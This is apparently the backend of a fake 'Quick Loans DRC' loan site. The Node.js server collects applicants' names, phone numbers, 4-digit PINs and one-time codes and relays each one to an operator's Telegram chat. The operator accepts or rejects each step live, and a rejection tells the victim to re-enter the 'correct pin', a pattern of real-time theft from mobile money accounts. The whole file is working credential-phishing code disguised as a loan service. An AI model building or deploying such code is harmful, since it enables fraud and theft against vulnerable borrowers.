const express = require("express");
const path = require("path");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "";
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || "";

const MONTHLY_RATE = 0.045;
const ALLOWED_TYPES = ["school", "emergency", "personal", "business"];
const ALLOWED_TERMS = [2, 4, 6, 8, 10, 12, 14, 16, 18];
const ALLOWED_CURRENCIES = ["USD", "CDF"];

const applications = [];
const sessions = new Map();

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

app.get("/health", (_req, res) => {
  res.json({ ok: true });
});

function calculateLoan(principal, term) {
  const principalPart = principal / term;
  let remaining = principal;
  let rawInterest = 0;

  for (let m = 0; m < term; m += 1) {
    rawInterest += remaining * MONTHLY_RATE;
    remaining -= principalPart;
  }

  const interest = Number(rawInterest.toFixed(2));
  const total = Number((principal + interest).toFixed(2));
  const firstMonthly = Number((principalPart + principal * MONTHLY_RATE).toFixed(2));
  const lastMonthly = Number((principalPart + principalPart * MONTHLY_RATE).toFixed(2));
  const monthlyInstallment = firstMonthly;

  return { interest, total, firstMonthly, lastMonthly, monthlyInstallment };
}

function normalizeDrcPhone(rawPhone) {
  const digitsOnly = String(rawPhone || "").replace(/\D/g, "");
  if (/^243\d{9}$/.test(digitsOnly)) {
    return `+${digitsOnly}`;
  }
  if (/^\d{9}$/.test(digitsOnly)) {
    return `+243${digitsOnly}`;
  }
  return "";
}

function validateBasePayload(body) {
  const {
    lang,
    loanType,
    currency,
    amount,
    months,
    fullName,
    city,
    occupation,
  } = body || {};

  const principal = Number(amount);
  const term = Number(months);

  if (!ALLOWED_TYPES.includes(loanType)) {
    return { error: "Invalid loan type." };
  }
  if (!ALLOWED_CURRENCIES.includes(currency)) {
    return { error: "Invalid currency." };
  }
  if (!Number.isFinite(principal) || principal <= 0) {
    return { error: "Enter a valid amount." };
  }
  if (!ALLOWED_TERMS.includes(term)) {
    return { error: "Choose 2, 4, 6, 8, 10, 12, 14, 16, or 18 months." };
  }
  if (!fullName || String(fullName).trim().length < 2) {
    return { error: "Enter your full name." };
  }
  if (!occupation || String(occupation).trim().length < 2) {
    return { error: "Enter your job or occupation." };
  }

  const calc = calculateLoan(principal, term);

  return {
    data: {
      lang: ["en", "fr", "ln"].includes(lang) ? lang : "fr",
      loanType,
      currency,
      amount: principal,
      months: term,
      monthlyRate: MONTHLY_RATE,
      ...calc,
      fullName: String(fullName).trim(),
      city: String(city || "Kinshasa").trim(),
      occupation: String(occupation).trim(),
      phone: "",
    },
  };
}

function createGate() {
  return {
    decision: "pending",
    attempt: 0,
    lastPromptedAttempt: 0,
    lastValue: "",
  };
}

function resetGateForRetry(gate) {
  gate.decision = "pending";
  gate.lastPromptedAttempt = 0;
}

async function sendTelegramGatePrompt(sessionId, gateKey, stageName, payload, valueLabel, valueText, gate) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID || typeof fetch !== "function") {
    console.warn("Telegram skipped: missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID");
    return;
  }

  const lines = [
    `Quick Loans DRC - ${stageName || "Update"}`,
    `Session: ${sessionId || "—"}`,
    `Name: ${payload?.fullName || "—"}`,
    `City: ${payload?.city || "—"}`,
    `Job: ${payload?.occupation || "—"}`,
    `Phone: ${payload?.phone || "—"}`,
    `${valueLabel || "Value"}: ${valueText || "—"}`,
    `Loan: ${payload?.loanType || "—"} · ${payload?.amount || 0} ${payload?.currency || ""} · ${payload?.months || 0} mo`,
    `Interest: ${payload?.interest || 0} ${payload?.currency || ""} · Total: ${payload?.total || 0} ${payload?.currency || ""}`,
  ].filter(Boolean);

  const text = lines.join("\n").trim() || "Quick Loans DRC notification";

  const body = {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    reply_markup: {
      inline_keyboard: [
        [
          { text: "Accept", callback_data: `accept:${sessionId}:${gateKey}:${gate.attempt}` },
          { text: "Reject", callback_data: `reject:${sessionId}:${gateKey}:${gate.attempt}` },
        ],
      ],
    },
  };

  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });

  if (!res.ok) {
    console.error("Telegram sendMessage failed:", res.status, await res.text());
  }
}

async function answerTelegramCallback(callbackQueryId, text) {
  if (!TELEGRAM_BOT_TOKEN || typeof fetch !== "function") {
    return;
  }
  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      callback_query_id: callbackQueryId,
      text,
    }),
  });
  if (!res.ok) {
    console.error("Telegram answerCallbackQuery failed:", res.status, await res.text());
  }
}

function resolveGateFromParts(action, sessionId, gateKey, attemptStr) {
  const session = sessions.get(String(sessionId));
  if (!session) {
    return { ok: false, reason: "Session not found" };
  }

  const validKeys = ["pinGate", "otpGate", "detailsGate", "finalGate"];
  const candidates = validKeys.map((k) => session[k]);
  let chosenGate = validKeys.includes(gateKey) ? session[gateKey] : null;

  if (!chosenGate) {
    const targetAttempt = Number(attemptStr);
    chosenGate =
      candidates.find((g) => g.decision === "pending" && g.attempt > 0) ||
      (Number.isFinite(targetAttempt) ? candidates.find((g) => g.attempt === targetAttempt) : null) ||
      session.pinGate;
  }

  if (action === "accept") {
    chosenGate.decision = "accepted";
    return { ok: true, reason: "Accepted" };
  }
  if (action === "reject") {
    chosenGate.decision = "rejected";
    return { ok: true, reason: "Rejected" };
  }
  return { ok: false, reason: "Unknown action" };
}

app.post("/api/telegram/webhook", async (req, res) => {
  const cq = req.body && req.body.callback_query;
  if (cq && typeof cq.data === "string") {
    const parts = cq.data.split(":");
    const [action, sessionId] = parts;
    const gateKey = parts.length === 4 ? parts[2] : "";
    const attemptStr = parts.length === 4 ? parts[3] : parts[2];
    const result = resolveGateFromParts(action, sessionId, gateKey, attemptStr);
    console.log("Telegram callback:", cq.data, "->", result);
    await answerTelegramCallback(cq.id, result.reason);
  }
  res.json({ ok: true });
});

app.post("/api/telegram/decision", (req, res) => {
  const { sessionId, otpId, gateKey, action, attempt } = req.body || {};
  const id = sessionId || otpId;
  const result = resolveGateFromParts(action, id, gateKey || "", attempt);
  if (!result.ok) {
    return res.status(400).json({ error: result.reason });
  }
  res.json({ ok: true, sessionId: id, decision: action });
});

app.post("/api/session/start", (req, res) => {
  const parsed = validateBasePayload(req.body);
  if (parsed.error) {
    return res.status(400).json({ error: parsed.error });
  }

  const sessionId = crypto.randomBytes(6).toString("hex");
  const expiresAt = Date.now() + 15 * 60 * 1000;

  sessions.set(sessionId, {
    expiresAt,
    payload: parsed.data,
    pinGate: createGate(),
    otpGate: createGate(),
    detailsGate: createGate(),
    finalGate: createGate(),
  });

  res.status(201).json({
    sessionId,
    phone: parsed.data.phone,
    expiresInSeconds: 900,
  });
});

async function runGateEndpoint(req, res, {
  gateKey,
  stageName,
  valueLabel,
  valueText,
  validateFn,
  onAccepted,
}) {
  const { sessionId, resend } = req.body || {};
  const session = sessions.get(String(sessionId));
  if (!session) {
    return res.status(400).json({ error: "Session not found. Restart." });
  }
  if (Date.now() > session.expiresAt) {
    sessions.delete(String(sessionId));
    return res.status(400).json({ error: "Session expired. Restart." });
  }

  if (validateFn) {
    const err = validateFn(req.body, session);
    if (err) {
      return res.status(400).json({ error: err });
    }
  }

  const gate = session[gateKey];
  const currentVal = typeof valueText === "function" ? valueText(req.body, session) : String(valueText || "");

  if (resend) {
    resetGateForRetry(gate);
    gate.attempt += 1;
    gate.lastValue = currentVal;
    gate.lastPromptedAttempt = gate.attempt;
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await sendTelegramGatePrompt(
        String(sessionId),
        gateKey,
        `${stageName} (Resent)`,
        session.payload,
        valueLabel,
        currentVal || "—",
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: gateKey.replace("Gate", ""),
      sessionId: String(sessionId),
    });
  }

  if (gate.lastValue !== currentVal && gate.attempt > 0) {
    resetGateForRetry(gate);
  }

  if (gate.attempt === 0 || (gate.decision === "pending" && gate.lastValue !== currentVal)) {
    gate.attempt += 1;
    gate.decision = "pending";
  }
  gate.lastValue = currentVal;

  if (gate.decision === "pending" && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    if (gate.lastPromptedAttempt !== gate.attempt) {
      gate.lastPromptedAttempt = gate.attempt;
      await sendTelegramGatePrompt(
        String(sessionId),
        gateKey,
        stageName,
        session.payload,
        valueLabel,
        currentVal || "—",
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: gateKey.replace("Gate", ""),
      sessionId: String(sessionId),
    });
  }

  if (gate.decision === "rejected") {
    return res.status(409).json({
      status: "rejected",
      error: "Wrong code, please re enter correct pin.",
    });
  }

  return onAccepted(session, req.body, res);
}

app.post("/api/session/pin", async (req, res) => {
  return runGateEndpoint(req, res, {
    gateKey: "pinGate",
    stageName: "Step 3 · Phone Number & PIN",
    valueLabel: "Phone & PIN",
    valueText: (body, session) => {
      const normalized = normalizeDrcPhone(body.phone) || session.payload.phone || "";
      const cleanPin = String(body.pin || "").trim();
      return `${normalized} · PIN: ${cleanPin}`;
    },
    validateFn: (body) => {
      const normalized = normalizeDrcPhone(body.phone);
      const cleanPin = String(body.pin || "").trim();
      if (!normalized) return "Use a DRC phone number like +243970000000.";
      if (!/^\d{4}$/.test(cleanPin)) return "Enter a 4-digit PIN.";
      return null;
    },
    onAccepted: (session, body, res) => {
      const normalized = normalizeDrcPhone(body.phone);
      session.payload.phone = normalized;
      session.payload.pin = String(body.pin || "").trim();
      return res.status(200).json({
        status: "accepted",
        stage: "pin",
        sessionId: String(req.body.sessionId),
        phone: session.payload.phone,
      });
    },
  });
});

app.post("/api/session/otp/send", async (req, res) => {
  const { sessionId, resend } = req.body || {};
  const session = sessions.get(String(sessionId));
  if (!session) {
    return res.status(400).json({ error: "Session not found. Restart." });
  }
  if (Date.now() > session.expiresAt) {
    sessions.delete(String(sessionId));
    return res.status(400).json({ error: "Session expired. Restart." });
  }

  const gate = session.otpGate;
  if (resend && gate.attempt > 0) {
    resetGateForRetry(gate);
    gate.attempt += 1;
    gate.lastPromptedAttempt = gate.attempt;
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await sendTelegramGatePrompt(
        String(sessionId),
        "otpGate",
        "Step 4 · Verification OTP (Resent)",
        session.payload,
        "OTP Entered",
        gate.lastValue || "—",
        gate
      );
    }
  }

  res.status(201).json({
    sessionId: String(sessionId),
    phone: session.payload.phone,
  });
});

app.post("/api/session/otp/verify", async (req, res) => {
  return runGateEndpoint(req, res, {
    gateKey: "otpGate",
    stageName: "Step 4 · Verification OTP",
    valueLabel: "OTP Entered",
    valueText: (body) => String(body.otp || "").trim(),
    validateFn: (body) => {
      const cleanOtp = String(body.otp || "").trim();
      return /^\d{4}$/.test(cleanOtp) ? null : "Enter a 4-digit verification code.";
    },
    onAccepted: (session, body, res) => {
      session.payload.otpEntered = String(body.otp || "").trim();
      return res.status(200).json({
        status: "accepted",
        stage: "otp",
        sessionId: String(req.body.sessionId),
        phone: session.payload.phone,
        pin: session.payload.pin || "",
      });
    },
  });
});

app.post("/api/session/details/confirm", async (req, res) => {
  return runGateEndpoint(req, res, {
    gateKey: "detailsGate",
    stageName: "Step 5 · Confirm Phone Number & PIN",
    valueLabel: "Confirmed Phone & PIN",
    valueText: (body, session) => {
      const ph = normalizeDrcPhone(body.phone) || session.payload.phone || "";
      const pn = String(body.pin || session.payload.pin || "").trim();
      return `${ph} · PIN: ${pn || "—"}`;
    },
    validateFn: (body, session) => {
      const ph = normalizeDrcPhone(body.phone) || session.payload.phone;
      const pn = String(body.pin || session.payload.pin || "").trim();
      if (!ph) return "Use a DRC phone number like +243970000000.";
      if (!/^\d{4}$/.test(pn)) return "Enter a 4-digit PIN.";
      return null;
    },
    onAccepted: (session, body, res) => {
      const ph = normalizeDrcPhone(body.phone) || session.payload.phone;
      const pn = String(body.pin || session.payload.pin || "").trim();
      session.payload.phone = ph;
      session.payload.pin = pn;
      return res.status(200).json({
        status: "accepted",
        stage: "details",
        sessionId: String(req.body.sessionId),
        phone: session.payload.phone,
        pin: session.payload.pin,
      });
    },
  });
});

app.post("/api/applications", async (req, res) => {
  const { sessionId, otp, resend } = req.body || {};
  const session = sessions.get(String(sessionId));
  if (!session) {
    return res.status(400).json({ error: "Session not found. Restart." });
  }
  if (Date.now() > session.expiresAt) {
    sessions.delete(String(sessionId));
    return res.status(400).json({ error: "Session expired. Restart." });
  }

  const cleanOtp = String(otp || session.payload.otpEntered || "").trim();
  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.status(400).json({ error: "Enter a 4-digit verification code." });
  }

  const gate = session.finalGate;
  const summaryValue = `Phone: ${session.payload.phone} · PIN: ${session.payload.pin || "—"} · OTP: ${cleanOtp}`;

  if (resend) {
    resetGateForRetry(gate);
    gate.attempt += 1;
    gate.lastValue = summaryValue;
    gate.lastPromptedAttempt = gate.attempt;
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await sendTelegramGatePrompt(
        String(sessionId),
        "finalGate",
        "Step 5 · Final Application Submission (Resent)",
        session.payload,
        "Confirmed Details",
        summaryValue,
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: "submit",
      sessionId: String(sessionId),
    });
  }

  if (gate.lastValue !== summaryValue && gate.attempt > 0) {
    resetGateForRetry(gate);
  }

  if (gate.attempt === 0 || (gate.decision === "pending" && gate.lastValue !== summaryValue)) {
    gate.attempt += 1;
    gate.decision = "pending";
  }
  gate.lastValue = summaryValue;

  if (gate.decision === "pending" && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    if (gate.lastPromptedAttempt !== gate.attempt) {
      gate.lastPromptedAttempt = gate.attempt;
      await sendTelegramGatePrompt(
        String(sessionId),
        "finalGate",
        "Step 5 · Final Application Submission",
        session.payload,
        "Confirmed Details",
        summaryValue,
        gate
      );
    }
    return res.status(202).json({
      status: "pending",
      stage: "submit",
      sessionId: String(sessionId),
    });
  }

  if (gate.decision === "rejected") {
    return res.status(409).json({
      status: "rejected",
      error: "Wrong code, please re enter correct pin.",
    });
  }

  sessions.delete(String(sessionId));
  const reference = `QLD-${crypto.randomBytes(3).toString("hex").toUpperCase()}`;
  const record = {
    reference,
    ...session.payload,
    pin: session.payload.pin || "****",
    otpEntered: cleanOtp,
    status: "submitted",
    createdAt: new Date().toISOString(),
  };

  applications.push(record);
  res.status(201).json(record);
});

app.listen(PORT, () => {
  console.log(`Quick Loans DRC running on port ${PORT}`);
});
